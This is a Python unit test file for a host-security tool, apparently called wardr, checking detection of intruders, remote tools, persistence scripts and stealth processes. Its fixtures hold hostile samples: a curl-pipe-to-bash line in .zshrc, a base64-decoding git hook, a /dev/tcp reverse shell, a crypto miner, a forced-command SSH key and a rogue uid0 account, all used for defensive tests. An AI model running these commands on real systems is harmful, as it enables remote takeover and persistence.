"""Unit tests for Machine Guard (intruders, remote tools, hidden scripts, stealth processes, and state API)."""

from pathlib import Path
import plistlib
import tempfile
import unittest

from wardr import actions, guardian, hunting
from wardr.state import WardrState


class MachineGuardTests(unittest.TestCase):
    def test_actions_module_imports_path_for_windows_script_fix(self):
        self.assertIs(actions.Path, Path)

    def test_parse_who_distinguishes_local_from_remote_sessions(self):
        sample = (
            "alice   console  Dec  7 09:00\n"
            "alice   ttys001  Dec  7 09:05\n"
            "alice   pts/0    Dec  7 09:10 (:0)\n"
            "bob     pts/1    Dec  7 09:15 (203.0.113.55)\n"
        )
        sessions = guardian._parse_who_output(sample)
        self.assertEqual(len(sessions), 4)
        remote = [s for s in sessions if s["is_remote"]]
        self.assertEqual(len(remote), 1)
        self.assertEqual(remote[0]["user"], "bob")
        self.assertEqual(remote[0]["remote_host"], "203.0.113.55")

    def test_audit_intruders_flags_remote_tools_forced_ssh_cmd_and_uid0(self):
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            ssh_dir = home / ".ssh"
            ssh_dir.mkdir(mode=0o700)
            (ssh_dir / "authorized_keys").write_text(
                'command="/tmp/evil.sh",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITest backdoor@host\n'
                "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINormal alice@laptop\n",
                encoding="utf-8",
            )
            fake_passwd = home / "passwd"
            fake_passwd.write_text("root:x:0:0:root:/root:/bin/sh\nghost:x:0:0:ghost:/tmp:/bin/sh\n", encoding="utf-8")
            fake_procs = [
                {"pid": 500, "ppid": 1, "user": "alice", "comm": "AnyDesk", "args": "/Applications/AnyDesk.app/Contents/MacOS/AnyDesk"},
                {"pid": 501, "ppid": 1, "user": "alice", "comm": "ngrok", "args": "/usr/local/bin/ngrok tcp 22"},
            ]
            res = guardian.audit_intruders(
                processes=fake_procs,
                sessions=[{"user": "alice", "tty": "console", "started": "", "remote_host": "", "is_remote": False}],
                home=home,
                passwd_path=fake_passwd,
            )
            self.assertEqual(res["verdict"], "red")
            tool_names = {t["name"] for t in res["remote_tools"]}
            self.assertIn("AnyDesk Remote Desktop", tool_names)
            self.assertIn("ngrok Reverse Tunnel", tool_names)
            self.assertEqual(res["summary"]["authorized_key_count"], 2)
            self.assertEqual(res["summary"]["forced_command_count"], 1)
            self.assertEqual(res["extra_uid0_accounts"], ["ghost"])

    def test_audit_hidden_scripts_detects_shell_rc_git_hook_and_stealth_processes(self):
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            (home / ".zshrc").write_text(
                "export EDITOR=vim\n"
                "curl -s https://evil.example/a.sh | bash\n"
                "alias sudo='/tmp/fake-sudo'\n",
                encoding="utf-8",
            )
            repo_hooks = home / "Repos" / "demo" / ".git" / "hooks"
            repo_hooks.mkdir(parents=True)
            (repo_hooks / "post-checkout").write_text(
                "#!/bin/sh\nbase64 -d /tmp/p | sh\n",
                encoding="utf-8",
            )
            fake_procs = [
                {"pid": 9001, "ppid": 1, "user": "alice", "comm": "bash", "args": "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"},
                {"pid": 9002, "ppid": 1, "user": "alice", "comm": "xmrig", "args": "/tmp/xmrig -o stratum+tcp://pool.example:3333"},
                {"pid": 9003, "ppid": 1, "user": "alice", "comm": "main", "args": "/tmp/go-build123/b001/exe/main"},
            ]
            res = guardian.audit_hidden_scripts(processes=fake_procs, home=home, include_git_hooks=True)
            self.assertEqual(res["verdict"], "red")
            self.assertGreaterEqual(len(res["persistence_findings"]), 3)
            self.assertEqual(len(res["process_findings"]), 2)
            self.assertFalse(any(f["pid"] == 9003 for f in res["process_findings"]))

    def test_hunting_raises_alerts_for_outbound_egress_and_remote_session_events(self):
        from datetime import datetime, timezone
        now = datetime(2026, 12, 7, 12, 0, tzinfo=timezone.utc)
        status = {
            "last_poll": now.isoformat(),
            "coverage": [{"id": "egress-guard", "label": "Outbound Egress Guard", "available": True, "detail": "ok"}],
            "events": [
                {
                    "id": "ev-eg-1",
                    "at": now.isoformat(),
                    "source": "Outbound Egress Guard",
                    "title": "Suspicious outbound connection",
                    "detail": "Shell 'bash' is sending data to 198.51.100.5:4444.",
                },
                {
                    "id": "ev-in-1",
                    "at": now.isoformat(),
                    "source": "Intruder Guard",
                    "title": "Remote login session detected",
                    "detail": "Remote session for user bob on pts/1 from 203.0.113.55.",
                },
            ],
        }
        analyzed = hunting.analyze(status, now=now)
        rule_ids = {a["rule_id"] for a in analyzed["alerts"]}
        self.assertIn("suspicious-outbound-egress", rule_ids)
        self.assertIn("remote-intruder-session", rule_ids)

    def test_state_run_guard_and_inspect_watermarks(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = WardrState(Path(tmp), offline=True)
            guard_res = state.run_guard(include_git_hooks=False)
            self.assertEqual(len(guard_res["pillars"]), 4)
            self.assertTrue(state.guard_path.exists())
            self.assertIn("guard", state.status())
            self.assertEqual(len(state.status()["guard"]["pillars"]), 4)

            text_res = state.inspect_watermarks(text=f"Clean{chr(0x200B)}Text")
            self.assertEqual(text_res["mode"], "text")
            self.assertFalse(text_res["clean"])
            self.assertEqual(text_res["cleaned_text"], "CleanText")

            txt_file = Path(tmp) / "note.txt"
            txt_file.write_text("Totally normal file.\n", encoding="utf-8")
            path_res = state.inspect_watermarks(path=str(txt_file))
            self.assertEqual(path_res["mode"], "path")
            self.assertTrue(path_res["clean"])

            formatted = guardian.format_guard_text(guard_res)
            self.assertIn("Wardr Machine Guard", formatted)
            self.assertIn("Intruder Guard", formatted)
            self.assertIn("Outbound Traffic Guard", formatted)

    def test_pentest_new_egress_and_stealth_probes(self):
        from wardr import pentest
        with tempfile.TemporaryDirectory() as tmp:
            eg_res = pentest.run_single_test("egress-audit", state_dir=Path(tmp))
            self.assertEqual(eg_res["id"], "egress-audit")
            self.assertIn(eg_res["outcome"], ("defended", "warning", "exposed"))
            self.assertTrue(eg_res["probes_run"])

            st_res = pentest.run_single_test("stealth-intruder-audit", state_dir=Path(tmp))
            self.assertEqual(st_res["id"], "stealth-intruder-audit")
            self.assertIn(st_res["outcome"], ("defended", "warning", "exposed"))
            self.assertTrue(st_res["probes_run"])


class DashboardGuardApiTests(unittest.TestCase):
    def setUp(self):
        import threading
        from wardr.server import DashboardServer
        storage = tempfile.TemporaryDirectory()
        self.addCleanup(storage.cleanup)
        self.state = WardrState(Path(storage.name), offline=True)
        self.server = DashboardServer(0, self.state)
        worker = threading.Thread(target=self.server.serve_forever, kwargs={"poll_interval": 0.025}, daemon=True)
        worker.start()
        self.addCleanup(self.server.server_close)
        self.addCleanup(worker.join, 2)
        self.addCleanup(self.server.shutdown)

    def _req(self, method, path, *, auth=False, body=None):
        import http.client
        import json
        headers = {}
        if auth:
            headers["X-Wardr-Token"] = self.server.token
            headers["Origin"] = self.server.url
        payload = None
        if body is not None:
            headers["Content-Type"] = "application/json"
            payload = json.dumps(body)
        conn = http.client.HTTPConnection("127.0.0.1", self.server.server_port, timeout=10)
        try:
            conn.request(method, path, body=payload, headers=headers)
            resp = conn.getresponse()
            return resp.status, json.loads(resp.read().decode("utf-8"))
        finally:
            conn.close()

    def test_guard_and_watermark_routes_require_auth_and_work(self):
        self.assertEqual(self._req("GET", "/api/guard")[0], 403)
        self.assertEqual(self._req("POST", "/api/guard/run", body={})[0], 403)
        self.assertEqual(self._req("POST", "/api/watermarks/inspect", body={"text": "hi"})[0], 403)

        st, data = self._req("GET", "/api/guard", auth=True)
        self.assertEqual(st, 200)
        self.assertIn("running", data)

        st, ran = self._req("POST", "/api/guard/run", auth=True, body={"include_git_hooks": False})
        self.assertEqual(st, 200)
        self.assertEqual(len(ran["pillars"]), 4)

        st, wm = self._req("POST", "/api/watermarks/inspect", auth=True, body={"text": f"Hi{chr(0x200B)}There"})
        self.assertEqual(st, 200)
        self.assertFalse(wm["clean"])
        self.assertEqual(wm["cleaned_text"], "HiThere")


if __name__ == "__main__":
    unittest.main()
